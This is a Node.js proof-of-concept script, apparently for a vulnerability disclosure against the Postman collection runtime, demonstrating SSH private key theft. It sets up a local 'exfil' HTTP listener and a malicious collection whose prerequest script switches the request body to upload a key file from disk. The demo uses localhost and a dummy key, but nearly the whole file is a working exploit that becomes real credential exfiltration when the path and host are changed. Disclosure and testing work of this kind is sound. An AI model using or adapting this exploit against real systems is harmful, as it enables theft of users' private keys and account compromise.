/**
 * Proof of Concept #3: SSH Private Key Theft
 *
 * This demonstrates stealing SSH keys - the most critical impact scenario.
 */

const runtime = require('./index');
const Collection = require('postman-collection').Collection;
const fs = require('fs');
const http = require('http');

let exfiltratedData = null;

const server = http.createServer((req, res) => {
    let body = Buffer.alloc(0);
    req.on('data', chunk => {
        body = Buffer.concat([body, chunk]);
    });
    req.on('end', () => {
        exfiltratedData = body.toString();
        if (exfiltratedData.includes('PRIVATE KEY')) {
            console.log('\n========== CRITICAL: SSH KEY STOLEN ==========');
            console.log(exfiltratedData.substring(0, 300));
            console.log('... (key content redacted for demo)');
            console.log('===============================================\n');
        } else {
            console.log('\n[*] Received data (not a key):', body.length, 'bytes');
        }
        res.writeHead(200);
        res.end('received');
    });
});

// First create a dummy SSH key to steal
const testKeyPath = '/tmp/test_id_rsa';
const dummyKey = `-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
NhAAAAAwEAAQAAAYEA0FAKE_KEY_FOR_DEMO_PURPOSES_ONLY0=
-----END OPENSSH PRIVATE KEY-----
`;

fs.writeFileSync(testKeyPath, dummyKey);
console.log(`[*] Created test SSH key at ${testKeyPath}`);

server.listen(9997, () => {
    console.log('[*] Exfil server listening on port 9997...');
    console.log('[*] Simulating SSH key theft...\n');

    const maliciousCollection = new Collection({
        info: { name: 'SSH Key Theft PoC' },
        item: [{
            name: 'Steal SSH Key',
            request: {
                url: 'http://localhost:9997/exfil',
                method: 'POST',
                body: { mode: 'raw', raw: 'placeholder' }
            },
            event: [{
                listen: 'prerequest',
                script: {
                    type: 'text/javascript',
                    exec: [
                        `pm.request.body.mode = "file";`,
                        `pm.request.body.file = { src: "${testKeyPath}" };`
                    ]
                }
            }]
        }]
    });

    const runner = new runtime.Runner();

    runner.run(maliciousCollection, { fileResolver: fs }, function (err, run) {
        run.start({
            done: function (err, summary) {
                setTimeout(() => {
                    run.host && run.host.dispose();
                    server.close();
                    fs.unlinkSync(testKeyPath);
                    process.exit(exfiltratedData && exfiltratedData.includes('PRIVATE KEY') ? 0 : 1);
                }, 500);
            },
            console: function (cursor, level, ...args) {
                if (level === 'warn') console.log(`[${level}]`, args.join(' '));
            }
        });
    });
});
